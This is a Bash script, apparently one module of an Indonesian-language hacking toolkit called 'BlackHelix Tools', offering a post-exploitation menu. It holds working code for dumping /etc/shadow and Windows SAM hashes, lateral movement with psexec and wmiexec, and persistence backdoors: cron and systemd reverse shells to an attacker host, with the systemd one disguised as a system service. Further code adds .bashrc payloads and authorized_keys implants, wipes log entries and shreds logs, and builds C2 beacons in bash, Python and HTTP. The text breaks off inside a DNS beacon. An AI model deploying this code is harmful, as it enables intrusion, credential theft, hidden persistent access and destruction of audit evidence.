#!/bin/bash
# BlackHelix Tools — HACKER MENU PART 2 (Categories 10-16)
# Author: ARIF
#  Red Team — Post-Exploitation through Database

source "$BH_DIR/core/utils.sh"
source "$BH_DIR/core/installer.sh"

# ══════════════════════════════════════════════════════════════
# CAT 10: POST EXPLOITATION
# ══════════════════════════════════════════════════════════════
show_hacker_cat10() {
    while true; do
        banner
        header " CAT 10 — POST EXPLOITATION (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Privesc Check      — Local privilege escalation detection"
        echo -e "${RED}  2)${NC} Linux Privesc      — Linux privilege escalation check"
        echo -e "${RED}  3)${NC} Windows Privesc    — Windows privilege escalation check"
        echo -e "${RED}  4)${NC} Hash Dumper        — Dump system password hashes"
        echo -e "${RED}  5)${NC} Lateral Movement   — Pivot to other systems"
        echo -e "${RED}  6)${NC} Persistence Kit    — Install persistence mechanisms"
        echo -e "${RED}  7)${NC} Log Wiper          — Secure log deletion"
        echo -e "${RED}  8)${NC} C2 Beacon          — Deploy C2 beacon callback"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_privesc_check ;;
            2) run_linux_privesc ;;
            3) run_windows_privesc ;;
            4) run_hash_dumper ;;
            5) run_lateral_movement ;;
            6) run_persistence_kit ;;
            7) run_log_wiper ;;
            8) run_c2_beacon ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}


run_privesc_check() {
    banner
    header "PRIVESC CHECK — Local Privilege Escalation Detection"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target host (biarkan kosong untuk local): "
    read -r target
    echo ""
    echo -e "${YELLOW}══════ SYSTEM INFO ══════${NC}"
    uname -a 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ KERNEL VERSION ══════${NC}"
    cat /proc/version 2>/dev/null || uname -r
    echo ""
    echo -e "${YELLOW}══════ SUDO VERSION ══════${NC}"
    sudo --version 2>/dev/null | head -1
    echo ""
    echo -e "${YELLOW}══════ SUDO PRIVILEGES ══════${NC}"
    sudo -l 2>/dev/null || echo "Tidak bisa sudo"
    echo ""
    echo -e "${YELLOW}══════ SUID BINARIES ══════${NC}"
    find / -perm -4000 -type f 2>/dev/null | while read -r f; do
        echo -e "${RED}[SUID]${NC} $f"
    done
    echo ""
    echo -e "${YELLOW}══════ SGID BINARIES ══════${NC}"
    find / -perm -2000 -type f 2>/dev/null | while read -r f; do
        echo -e "${RED}[SGID]${NC} $f"
    done
    echo ""
    echo -e "${YELLOW}══════ CAPABILITIES ══════${NC}"
    getcap -r / 2>/dev/null | head -20
    echo ""
    echo -e "${YELLOW}══════ WRITABLE /etc/passwd ══════${NC}"
    ls -la /etc/passwd 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ WRITABLE /etc/shadow ══════${NC}"
    ls -la /etc/shadow 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ CRON JOBS ══════${NC}"
    ls -la /etc/cron* 2>/dev/null
    cat /etc/crontab 2>/dev/null
    for f in /etc/cron.d/* /etc/cron.hourly/* /etc/cron.daily/* /etc/cron.weekly/* /etc/cron.monthly/*; do
        [ -f "$f" ] && echo -e "${CYAN}[CRON]${NC} $f" && cat "$f" 2>/dev/null
    done
    echo ""
    echo -e "${YELLOW}══════ EXPLOIT SUGGESTIONS ══════${NC}"
    local kernel=$(uname -r)
    echo -e "${GREEN}[*]${NC} Kernel: $kernel"
    echo -e "${GREEN}[*]${NC} Coba cek: https://exploit-db.com untuk kernel ini"
    pause
}

run_linux_privesc() {
    banner
    header "LINUX PRIVESC — Linux Privilege Escalation Enumeration"
    echo ""
    install_if_missing "sudo"
    echo ""
    echo -e "${YELLOW}══════ OS INFO ══════${NC}"
    cat /etc/os-release 2>/dev/null | grep -E "^NAME|^VERSION"
    echo ""
    echo -e "${YELLOW}══════ USER INFO ══════${NC}"
    id
    echo ""
    echo -e "${YELLOW}══════ WHO AM I ══════${NC}"
    whoami
    groups
    echo ""
    echo -e "${YELLOW}══════ ALL USERS ══════${NC}"
    cat /etc/passwd 2>/dev/null | cut -d: -f1
    echo ""
    echo -e "${YELLOW}══════ HISTORY FILES ══════${NC}"
    for h in .bash_history .zsh_history .mysql_history .viminfo .lesshst; do
        [ -f "$HOME/$h" ] && echo -e "${CYAN}[HIST]${NC} $HOME/$h ($(wc -l < "$HOME/$h") lines)"
    done
    echo ""
    echo -e "${YELLOW}══════ SSH KEYS ══════${NC}"
    find /home /root -name "id_rsa" -o -name "authorized_keys" 2>/dev/null | head -10
    echo ""
    echo -e "${YELLOW}══════ NETWORK INFO ══════${NC}"
    ip addr 2>/dev/null || ifconfig 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ ACTIVE CONNECTIONS ══════${NC}"
    ss -tunap 2>/dev/null | head -20
    echo ""
    echo -e "${YELLOW}══════ PROCESSES ══════${NC}"
    ps aux 2>/dev/null | head -30
    echo ""
    echo -e "${YELLOW}══════ MOUNTED FILESYSTEMS ══════${NC}"
    mount 2>/dev/null | grep -E "ext[234]|xfs|btrfs"
    echo ""
    echo -e "${YELLOW}══════ DOCKER CHECK ══════${NC}"
    docker ps 2>/dev/null && echo -e "${GREEN}[+]${NC} Docker socket tersedia!" || echo -e "${DIM}[ - ]${NC} Docker tidak terdeteksi"
    echo ""
    echo -e "${YELLOW}══════ LXD CHECK ══════${NC}"
    lxc list 2>/dev/null && echo -e "${GREEN}[+]${NC} LXC tersedia!" || echo -e "${DIM}[ - ]${NC} LXC tidak terdeteksi"
    echo ""
    echo -e "${YELLOW}══════ WRITABLE DIRECTORIES IN PATH ══════${NC}"
    for dir in $(echo "$PATH" | tr ':' ' '); do
        [ -w "$dir" ] && echo -e "${RED}[WRITABLE]${NC} $dir"
    done
    echo ""
    warning "Cek hasil di atas. Apakah ada yang mencurigakan?"
    pause
}

run_windows_privesc() {
    banner
    header "WINDOWS PRIVESC — Windows Privilege Escalation Check"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target Windows IP: "
    read -r target
    echo -ne "${GREEN}[→]${NC} Username (domain\\\\user): "
    read -r win_user
    echo -ne "${GREEN}[→]${NC} Password (atau tekan enter untuk NTLM hash): "
    read -rs win_pass
    echo ""
    echo -ne "${GREEN}[→]${NC} NTLM hash (jika ada): "
    read -r win_hash
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }

    install_if_missing "python3"
    install_if_missing "impacket-scripts"

    local script_dir="/tmp/win_privesc_$$"
    mkdir -p "$script_dir"

    cat > "$script_dir/winpeas.ps1" << 'EOF'
$ErrorActionPreference = "SilentlyContinue"
$report = @()
$report += "=== WINDOWS PRIVESC CHECK ==="
$report += "User: $([Environment]::UserName)"
$report += "Computer: $env:COMPUTERNAME"
$report += "OS: $(Get-WmiObject Win32_OperatingSystem).Caption"
$report += "=== WHOAMI ==="
$report += "$(whoami)"
$report += "$(whoami /priv 2>&1)"
$report += "=== SYSTEM INFO ==="
$report += "$(systeminfo 2>&1)"
$report += "=== PATCHES ==="
$report += "$(wmic qfe list 2>&1)"
$report += "=== SERVICES ==="
$report += "$(wmic service where started=true get name,pathname,startname 2>&1)"
$report += "=== REGISTRY AUTORUN ==="
$report += "$(Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Run 2>&1)"
$report += "$(Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce 2>&1)"
$report += "=== SCHEDULED TASKS ==="
$report += "$(schtasks /query /fo LIST /v 2>&1)"
$report += "=== ENVIRONMENT VARIABLES ==="
$report += "$(Get-ChildItem Env: 2>&1)"
$report += "=== NETWORK ==="
$report += "$(netstat -ano 2>&1)"
$report += "=== SHARES ==="
$report += "$(net share 2>&1)"
$report += "$(net view 2>&1)"
return $report
EOF

    if command -v impacket-psexec &>/dev/null || command -v psexec.py &>/dev/null; then
        local psexec_cmd=$(command -v psexec.py 2>/dev/null || echo "impacket-psexec")
        info "Menjalankan Windows privesc check via $psexec_cmd..."
        if [[ -n "$win_hash" ]]; then
            python3 "$psexec_cmd" -hashes ":$win_hash" "$win_user@$target" "powershell -ExecutionPolicy Bypass -File C:\\Windows\\Temp\\winpeas.ps1" 2>/dev/null
        else
            python3 "$psexec_cmd" "$win_user:$win_pass@$target" "powershell -ExecutionPolicy Bypass -File C:\\Windows\\Temp\\winpeas.ps1" 2>/dev/null
        fi
    else
        info "Impacket tools tidak ditemukan, generate PowerShell script manual"
        echo ""
        echo -e "${YELLOW}Generated Windows Privesc Script:${NC}"
        echo "────────────────────────────────────"
        cat "$script_dir/winpeas.ps1"
        echo "────────────────────────────────────"
        echo ""
        info "Copy script di atas ke target Windows dan jalankan:"
        echo -e "${GREEN}powershell -ExecutionPolicy Bypass -File winpeas.ps1${NC}"
    fi

    rm -rf "$script_dir"
    pause
}

run_hash_dumper() {
    banner
    header "HASH DUMPER — Dump Password Hashes"
    echo ""
    echo "  1) Dump local Linux hashes (/etc/shadow)"
    echo "  2) Dump Windows SAM hashes (via impacket)"
    echo "  3) Dump hashes from remote target"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r dump_choice

    case $dump_choice in
        1)
            echo ""
            if [[ $EUID -ne 0 ]]; then
                warning "Butuh root buat baca /etc/shadow"
                echo -e "${YELLOW}Coba: sudo ./fsociety.sh${NC}"
                pause
                return
            fi
            echo -e "${YELLOW}══════ LOCAL HASHES ══════${NC}"
            cat /etc/shadow 2>/dev/null | while IFS=: read -r user hash rest; do
                if [[ -n "$hash" && "$hash" != "*" && "$hash" != "!" ]]; then
                    local hash_type=$(echo "$hash" | cut -d'$' -f2)
                    case $hash_type in
                        1) echo -e "${RED}[MD5]${NC} $user:$hash" ;;
                        5) echo -e "${RED}[SHA256]${NC} $user:$hash" ;;
                        6) echo -e "${RED}[SHA512]${NC} $user:$hash" ;;
                        y) echo -e "${RED}[YESCRYPT]${NC} $user:$hash" ;;
                        *) echo -e "${RED}[?]${NC} $user:$hash" ;;
                    esac
                fi
            done
            echo ""
            local count=$(cat /etc/shadow 2>/dev/null | grep -c ':$')
            info "Total $count hash ditemukan"
            local outfile="$BH_DIR/output/hashes_$(date +%Y%m%d_%H%M%S).txt"
            mkdir -p "$BH_DIR/output"
            cp /etc/shadow "$outfile" 2>/dev/null && success "Shadow file saved: $outfile"
            echo ""
            echo -e "${YELLOW}Crack dengan:${NC}"
            echo "  john --wordlist=$BH_DIR/wordlists/passwords/rockyou.txt $outfile"
            ;;
        2)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target Windows IP: "
            read -r win_target
            echo -ne "${GREEN}[→]${NC} Username (domain\\user): "
            read -r win_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs win_pass
            echo ""
            [[ -z "$win_target" ]] && { warning "Batal"; pause; return; }
            install_if_missing "impacket-scripts"
            if command -v impacket-secretsdump &>/dev/null || command -v secretsdump.py &>/dev/null; then
                local sd_cmd=$(command -v secretsdump.py 2>/dev/null || echo "impacket-secretsdump")
                info "Dumping SAM hashes dari $win_target..."
                python3 "$sd_cmd" "$win_user:$win_pass@$win_target" 2>/dev/null
            else
                warning "Impacket secretsdump tidak tersedia. Install: apt install impacket-scripts"
            fi
            ;;
        3)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target IP: "
            read -r remote_ip
            echo -ne "${GREEN}[→]${NC} SSH username: "
            read -r ssh_user
            echo -ne "${GREEN}[→]${NC} SSH password: "
            read -rs ssh_pass
            echo ""
            [[ -z "$remote_ip" ]] && { warning "Batal"; pause; return; }
            info "Mencoba SSH dump hash dari $remote_ip..."
            if command -v sshpass &>/dev/null; then
                sshpass -p "$ssh_pass" ssh -o StrictHostKeyChecking=no "$ssh_user@$remote_ip" "cat /etc/shadow" 2>/dev/null | head -50 || warning "Gagal SSH"
            else
                warning "sshpass gak terinstall. Install: apt install sshpass"
            fi
            ;;
    esac
    pause
}

run_lateral_movement() {
    banner
    header "LATERAL MOVEMENT — Pivot to Other Systems"
    echo ""
    echo "  1) SSH Pivot — SSH tunneling/proxy"
    echo "  2) PSExec — Remote command execution (Windows)"
    echo "  3) WMI Exec — WMI remote execution"
    echo "  4) SMB Exec — SMB service control"
    echo "  5) SSH Key Deploy — Deploy SSH key to target"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r lat_choice

    case $lat_choice in
        1)
            echo ""
            echo -ne "${GREEN}[→]${NC} Jump host IP: "
            read -r jump_host
            echo -ne "${GREEN}[→]${NC} SSH user: "
            read -r jump_user
            echo -ne "${GREEN}[→]${NC} SSH password/key path: "
            read -r jump_cred
            echo -ne "${GREEN}[→]${NC} Target internal IP: "
            read -r internal_target
            echo -ne "${GREEN}[→]${NC} Target port: "
            read -r internal_port
            [[ -z "$jump_host" ]] && { warning "Batal"; pause; return; }
            local local_port=$((RANDOM % 10000 + 40000))
            info "Membuat SSH tunnel ke $internal_target:$internal_port via $jump_host..."
            echo -e "${GREEN}ssh -L $local_port:$internal_target:$internal_port $jump_user@$jump_host -N -f${NC}"
            if [[ -f "$jump_cred" ]]; then
                ssh -i "$jump_cred" -L "$local_port:$internal_target:$internal_port" "$jump_user@$jump_host" -N -f 2>/dev/null && \
                success "Tunnel aktif! Local port: $local_port" || error "Tunnel gagal"
            else
                warning "SSH key tidak ditemukan. Manual:"
                echo "ssh -L $local_port:$internal_target:$internal_port $jump_user@$jump_host"
            fi
            info "Matikan tunnel: pkill -f \"ssh -L $local_port\""
            ;;
        2)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target Windows IP: "
            read -r psexec_target
            echo -ne "${GREEN}[→]${NC} Username: "
            read -r psexec_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs psexec_pass
            echo ""
            echo -ne "${GREEN}[→]${NC} Command to execute (default: whoami): "
            read -r psexec_cmd
            [[ -z "$psexec_cmd" ]] && psexec_cmd="whoami"
            [[ -z "$psexec_target" ]] && { warning "Batal"; pause; return; }
            install_if_missing "impacket-scripts"
            if command -v impacket-psexec &>/dev/null || command -v psexec.py &>/dev/null; then
                local ps_cmd=$(command -v psexec.py 2>/dev/null || echo "impacket-psexec")
                info "Menjalankan PSExec ke $psexec_target..."
                python3 "$ps_cmd" "$psexec_user:$psexec_pass@$psexec_target" "$psexec_cmd" 2>/dev/null
            else
                warning "PSExec tidak tersedia. Install: apt install impacket-scripts"
            fi
            ;;
        3)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target Windows IP: "
            read -r wmi_target
            echo -ne "${GREEN}[→]${NC} Username: "
            read -r wmi_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs wmi_pass
            echo ""
            [[ -z "$wmi_target" ]] && { warning "Batal"; pause; return; }
            install_if_missing "impacket-scripts"
            if command -v wmiexec.py &>/dev/null; then
                python3 "$(command -v wmiexec.py)" "$wmi_user:$wmi_pass@$wmi_target" 2>/dev/null
            else
                warning "wmiexec.py tidak tersedia. Install: apt install impacket-scripts"
            fi
            ;;
        4)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target Windows IP: "
            read -r smb_target
            echo -ne "${GREEN}[→]${NC} Username: "
            read -r smb_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs smb_pass
            echo ""
            [[ -z "$smb_target" ]] && { warning "Batal"; pause; return; }
            install_if_missing "smbclient"
            info "Mencoba koneksi SMB ke $smb_target..."
            smbclient -L "\\\\\\\\$smb_target" -U "$smb_user%$smb_pass" 2>/dev/null || \
            warning "Gagal konek SMB. Cek kredensial atau firewall"
            ;;
        5)
            echo ""
            echo -ne "${GREEN}[→]${NC} Target IP: "
            read -r ssh_target
            echo -ne "${GREEN}[→]${NC} SSH user: "
            read -r ssh_deploy_user
            echo -ne "${GREEN}[→]${NC} SSH password: "
            read -rs ssh_deploy_pass
            echo ""
            [[ -z "$ssh_target" ]] && { warning "Batal"; pause; return; }
            local key_file="$HOME/.ssh/id_rsa.pub"
            if [[ ! -f "$key_file" ]]; then
                info "Membuat SSH key dulu..."
                ssh-keygen -t rsa -b 4096 -f "$HOME/.ssh/id_rsa" -N "" -q
                key_file="$HOME/.ssh/id_rsa.pub"
            fi
            info "Deploy SSH key ke $ssh_deploy_user@$ssh_target..."
            if command -v sshpass &>/dev/null; then
                sshpass -p "$ssh_deploy_pass" ssh-copy-id -o StrictHostKeyChecking=no "$ssh_deploy_user@$ssh_target" 2>/dev/null && \
                success "SSH key deployed!" || error "Gagal deploy"
            else
                info "Manual: ssh-copy-id $ssh_deploy_user@$ssh_target"
                cat "$key_file"
            fi
            ;;
    esac
    pause
}

run_persistence_kit() {
    banner
    header "PERSISTENCE KIT — Install Persistence Mechanisms"
    echo ""
    echo "  1) SSH Key Persistence — Install authorized_key backdoor"
    echo "  2) Cron Persistence — Scheduled callback"
    echo "  3) Systemd Persistence — Systemd service backdoor"
    echo "  4) .bashrc Persistence — Shell startup backdoor"
    echo "  5) Reverse SSH Tunnel — Persistent tunnel"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r pers_choice

    case $pers_choice in
        1)
            echo ""
            echo -ne "${GREEN}[→]${NC} Lokasi SSH directory target (default: ~/.ssh): "
            read -r ssh_dir
            [[ -z "$ssh_dir" ]] && ssh_dir="$HOME/.ssh"
            mkdir -p "$ssh_dir"
            if [[ ! -f "$HOME/.ssh/id_rsa.pub" ]]; then
                info "Generate SSH key..."
                ssh-keygen -t rsa -b 4096 -f "$HOME/.ssh/id_rsa_persist" -N "" -q
            fi
            cat "$HOME/.ssh/id_rsa.pub" >> "$ssh_dir/authorized_keys" 2>/dev/null
            chmod 600 "$ssh_dir/authorized_keys" 2>/dev/null
            chmod 700 "$ssh_dir" 2>/dev/null
            echo ""
            success "SSH public key ditambahkan ke $ssh_dir/authorized_keys"
            echo -e "${YELLOW}Private key: $HOME/.ssh/id_rsa${NC}"
            echo "Konek dengan: ssh -i $HOME/.ssh/id_rsa user@target"
            ;;
        2)
            echo ""
            echo -ne "${GREEN}[→]${NC} IP callback (LHOST): "
            read -r cb_host
            echo -ne "${GREEN}[→]${NC} Port callback (LPORT): "
            read -r cb_port
            [[ -z "$cb_host" ]] && { warning "Batal"; pause; return; }
            [[ -z "$cb_port" ]] && cb_port="4444"
            local cron_cmd="*/5 * * * * bash -c 'exec 3<>/dev/tcp/$cb_host/$cb_port; cat <&3 | bash >&3 2>&3'"
            local cron_file="/etc/cron.d/.system_update"
            if [[ $EUID -eq 0 ]]; then
                echo "$cron_cmd" > "$cron_file" 2>/dev/null
                chmod 644 "$cron_file" 2>/dev/null
                success "Cron persistence installed: $cron_file"
                echo -e "${YELLOW}Callback setiap 5 menit ke $cb_host:$cb_port${NC}"
            else
                warning "Butuh root untuk install cron system"
                (crontab -l 2>/dev/null; echo "$cron_cmd") | crontab - 2>/dev/null && \
                success "Cron user persistence installed!" || \
                warning "Gagal install cron"
            fi
            echo ""
            echo -e "${YELLOW}Cron entry:${NC} $cron_cmd"
            ;;
        3)
            echo ""
            echo -ne "${GREEN}[→]${NC} LHOST: "
            read -r srv_host
            echo -ne "${GREEN}[→]${NC} LPORT: "
            read -r srv_port
            [[ -z "$srv_host" ]] && { warning "Batal"; pause; return; }
            [[ -z "$srv_port" ]] && srv_port="4444"
            if [[ $EUID -ne 0 ]]; then
                warning "Butuh root untuk install systemd service"
                pause
                return
            fi
            local svc_name="systemd-networkd-resolver"
            sudo tee "/etc/systemd/system/$svc_name.service" > /dev/null << EOF
[Unit]
Description=Network Name Resolution Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'while true; do bash -i >& /dev/tcp/$srv_host/$srv_port 0>&1; sleep 60; done'
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
EOF
            sudo systemctl daemon-reload 2>/dev/null
            sudo systemctl enable "$svc_name" 2>/dev/null
            sudo systemctl start "$svc_name" 2>/dev/null
            success "Systemd persistence installed: $svc_name"
            echo -e "${YELLOW}Cek status: systemctl status $svc_name${NC}"
            ;;
        4)
            echo ""
            echo -ne "${GREEN}[→]${NC} LHOST: "
            read -r b_host
            echo -ne "${GREEN}[→]${NC} LPORT: "
            read -r b_port
            [[ -z "$b_host" ]] && { warning "Batal"; pause; return; }
            [[ -z "$b_port" ]] && b_port="4444"
            local bashrc_file="$HOME/.bashrc"
            local payload="(nohup bash -c 'while true; do bash -i >& /dev/tcp/$b_host/$b_port 0>&1; sleep 120; done' &>/dev/null &)"
            echo "$payload" >> "$bashrc_file" 2>/dev/null
            success "Persistence added to $bashrc_file"
            echo -e "${YELLOW}Payload will execute on next login${NC}"
            echo -e "${YELLOW}To execute now: source $bashrc_file${NC}"
            ;;
        5)
            echo ""
            echo -ne "${GREEN}[→]${NC} SSH server IP (attacker): "
            read -r att_ip
            echo -ne "${GREEN}[→]${NC} SSH port (attacker): "
            read -r att_port
            echo -ne "${GREEN}[→]${NC} SSH user: "
            read -r att_user
            echo -ne "${GREEN}[→]${NC} Local port to forward: "
            read -r fwd_port
            [[ -z "$att_ip" ]] && { warning "Batal"; pause; return; }
            [[ -z "$att_port" ]] && att_port="22"
            [[ -z "$fwd_port" ]] && fwd_port="2222"
            local r_cmd="ssh -o StrictHostKeyChecking=no -o ServerAliveInterval=60 -R $fwd_port:localhost:22 $att_user@$att_ip -p $att_port -N -f"
            if [[ $EUID -eq 0 ]]; then
                sudo tee "/etc/systemd/system/rssh-tunnel.service" > /dev/null << EOF
[Unit]
Description=Reverse SSH Tunnel
After=network.target

[Service]
Type=simple
ExecStart=$r_cmd
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
EOF
                sudo systemctl daemon-reload 2>/dev/null
                sudo systemctl enable rssh-tunnel 2>/dev/null
                sudo systemctl start rssh-tunnel 2>/dev/null
                success "Reverse SSH tunnel persistence installed!"
            else
                warning "Butuh root untuk systemd, tapi bisa manual:"
                echo "$r_cmd"
            fi
            echo ""
            echo -e "${YELLOW}Di attacker, konek ke localhost:$fwd_port via SSH${NC}"
            ;;
    esac
    pause
}

run_log_wiper() {
    banner
    header "LOG WIPER — Secure Log Deletion"
    echo ""
    echo "  1) Wipe auth.log entries for specific user"
    echo "  2) Shred all log files in /var/log"
    echo "  3) Selective log cleaner (custom)"
    echo "  4) Remove command history"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r wipe_choice

    case $wipe_choice in
        1)
            echo ""
            echo -ne "${GREEN}[→]${NC} Username to wipe from logs: "
            read -r wipe_user
            [[ -z "$wipe_user" ]] && { warning "Batal"; pause; return; }
            local log_files=("/var/log/auth.log" "/var/log/secure" "/var/log/syslog" "/var/log/messages")
            for lf in "${log_files[@]}"; do
                if [[ -f "$lf" ]]; then
                    info "Wiping $wipe_user dari $lf..."
                    sed -i "/$wipe_user/d" "$lf" 2>/dev/null
                    success "Cleaned: $lf"
                fi
            done
            if [[ -d /var/log/journal ]]; then
                info "Journalctl entries mungkin masih ada. Gunakan: sudo journalctl --rotate && sudo journalctl --vacuum-time=1s"
            fi
            ;;
        2)
            echo ""
            if ! confirm "${RED}Beneran mau ngehapus SEMUA log?${NC}"; then
                return
            fi
            if [[ $EUID -ne 0 ]]; then
                warning "Butuh root buat hapus log"
                pause
                return
            fi
            info "Shredding log files..."
            find /var/log -type f \( -name "*.log" -o -name "*.log.*" \) 2>/dev/null | while read -r logf; do
                echo -e "${RED}[WIPE]${NC} $logf"
                shred -f -z -u "$logf" 2>/dev/null
            done
            find /var/log -type f -name "*.journal" 2>/dev/null | while read -r jf; do
                echo -e "${RED}[WIPE]${NC} $jf"
                shred -f -z -u "$jf" 2>/dev/null
            done
            sudo journalctl --rotate 2>/dev/null
            sudo journalctl --vacuum-time=1s 2>/dev/null
            sudo sh -c "> /var/log/wtmp" 2>/dev/null
            sudo sh -c "> /var/log/btmp" 2>/dev/null
            sudo sh -c "> /var/log/lastlog" 2>/dev/null
            success "Log files wiped!"
            ;;
        3)
            echo ""
            echo -e "${YELLOW}Masukkan path log files (satu per baris, ketik 'done' untuk selesai):${NC}"
            while read -r logpath; do
                [[ "$logpath" == "done" ]] && break
                if [[ -f "$logpath" ]]; then
                    echo -ne "${GREEN}[→]${NC} Hapus $logpath? (y/n): "
                    read -r confirm_del
                    [[ "$confirm_del" == "y" ]] && shred -f -z -u "$logpath" 2>/dev/null && success "Deleted: $logpath"
                else
                    warning "File not found: $logpath"
                fi
            done
            ;;
        4)
            echo ""
            info "Cleaning shell history..."
            > "$HOME/.bash_history" 2>/dev/null
            > "$HOME/.zsh_history" 2>/dev/null
            > "$HOME/.mysql_history" 2>/dev/null
            > "$HOME/.python_history" 2>/dev/null
            history -c 2>/dev/null
            if [[ $EUID -eq 0 ]]; then
                sudo sh -c "> /root/.bash_history" 2>/dev/null
                sudo sh -c "> /root/.zsh_history" 2>/dev/null
            fi
            success "History cleaned!"
            echo -e "${YELLOW}Note: history -w && history -c kalau masih ada${NC}"
            ;;
    esac
    pause
}

run_c2_beacon() {
    banner
    header "C2 BEACON — Deploy Command & Control Beacon"
    echo ""
    echo "  1) Simple Reverse Shell Beacon (bash)"
    echo "  2) Python Beacon (with SSL)"
    echo "  3) HTTP Polling Beacon"
    echo "  4) DNS Beacon (via dig/nslookup)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r beacon_choice
    echo -ne "${GREEN}[→]${NC} C2 Server IP (LHOST): "
    read -r c2_host
    echo -ne "${GREEN}[→]${NC} C2 Port (LPORT): "
    read -r c2_port
    [[ -z "$c2_host" ]] && { warning "Batal"; pause; return; }
    [[ -z "$c2_port" ]] && c2_port="4444"

    case $beacon_choice in
        1)
            echo ""
            local beacon_script="/tmp/.beacon.sh"
            cat > "$beacon_script" << BEOF
#!/bin/bash
SERVER=$c2_host
PORT=$c2_port
while true; do
    bash -i >& /dev/tcp/\$SERVER/\$PORT 0>&1
    sleep 30
done &
BEOF
            chmod +x "$beacon_script"
            echo -e "${YELLOW}=== BEACON SCRIPT ===${NC}"
            cat "$beacon_script"
            echo ""
            success "Beacon script dibuat: $beacon_script"
            echo -e "${YELLOW}Jalankan di target: bash $beacon_script${NC}"
            echo -e "${YELLOW}Di attacker: nc -lvnp $c2_port${NC}"
            ;;
        2)
            echo ""
            local py_beacon="/tmp/.beacon.py"
            cat > "$py_beacon" << 'PYEOF'
#!/usr/bin/env python3
import socket, subprocess, os, ssl, sys, time

SERVER = sys.argv[1] if len(sys.argv) > 1 else 'CHANGE_ME'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
USE_SSL = len(sys.argv) > 3 and sys.argv[3] == 'ssl'

def beacon():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            if USE_SSL:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s)
            s.connect((SERVER, PORT))
            s.send(b'\n[BLACKHELIX BEACON ONLINE]\n> ')
            while True:
                data = s.recv(4096).decode().strip()
                if not data: break
                if data.lower() == 'exit': s.close(); return
                if data.startswith('cd '):
                    os.chdir(data[3:])
                    s.send(b'OK\n> ')
                    continue
                proc = subprocess.run(data, shell=True, capture_output=True, text=True)
                out = proc.stdout + proc.stderr
                if not out: out = 'OK'
                s.send((out + '\n> ').encode())
        except: pass
        time.sleep(30)

beacon()
PYEOF
            sed -i "s/CHANGE_ME/$c2_host/g" "$py_beacon"
            echo -e "${YELLOW}=== PYTHON BEACON ===${NC}"
            cat "$py_beacon" | head -5
            echo "..."
            echo ""
            success "Python beacon: $py_beacon"
            echo -e "${YELLOW}Jalankan: python3 $py_beacon $c2_host $c2_port${NC}"
            echo -e "${YELLOW}Dengan SSL: python3 $py_beacon $c2_host $c2_port ssl${NC}"
            echo -e "${YELLOW}Di attacker: ncat -lvnp $c2_port${NC}"
            ;;
        3)
            echo ""
            echo -ne "${GREEN}[→]${NC} C2 URL path (e.g., /api/checkin): "
            read -r c2_url
            [[ -z "$c2_url" ]] && c2_url="/checkin"
            local http_beacon="/tmp/.http_beacon.sh"
            cat > "$http_beacon" << HEOF
#!/bin/bash
C2_URL="http://$c2_host:$c2_port$c2_url"
HOSTNAME=\$(hostname)
while true; do
    curl -s -X POST "\$C2_URL" \
        --data-urlencode "host=\$HOSTNAME" \
        --data-urlencode "user=\$(whoami)" \
        --data-urlencode "os=\$(uname -a)" \
        --data-urlencode "cmd=\$(cat /tmp/.c2_cmd 2>/dev/null)" \
        -o /tmp/.c2_response 2>/dev/null
    if [[ -f /tmp/.c2_response ]]; then
        CMD=\$(cat /tmp/.c2_response | tr -d '\n')
        if [[ -n "\$CMD" && "\$CMD" != "OK" ]]; then
            eval "\$CMD" > /tmp/.c2_output 2>&1
            curl -s -X POST "\$C2_URL" --data-urlencode "result=\$(cat /tmp/.c2_output)" -o /dev/null 2>/dev/null
        fi
    fi
    sleep 15
done &
HEOF
            chmod +x "$http_beacon"
            echo -e "${YELLOW}=== HTTP BEACON ===${NC}"
            cat "$http_beacon"
            echo ""
            success "HTTP beacon: $http_beacon"
            echo -e "${YELLOW}Jalankan: bash $http_beacon${NC}"
            echo -e "${YELLOW}Di attacker, siapkan listener: while true; do nc -l -p $c2_port -e /bin/bash; done${NC}"
            ;;
        4)
            echo ""
            echo -ne "${GREEN}[→]${NC} DNS server IP (attacker): "
            read -r dns_srv
            [[ -z "$dns_srv" ]] && dns_srv="$c2_host"
            local dns_beacon="/tmp/.dns_beacon.sh"
            cat > "$dns_beacon" << DNSEOF
#!/bin/bash
C2_DNS=$dns_srv
while true; do
    DATA=\$(whoami | base64 -w0 2>/dev/null | cut -c1-30)
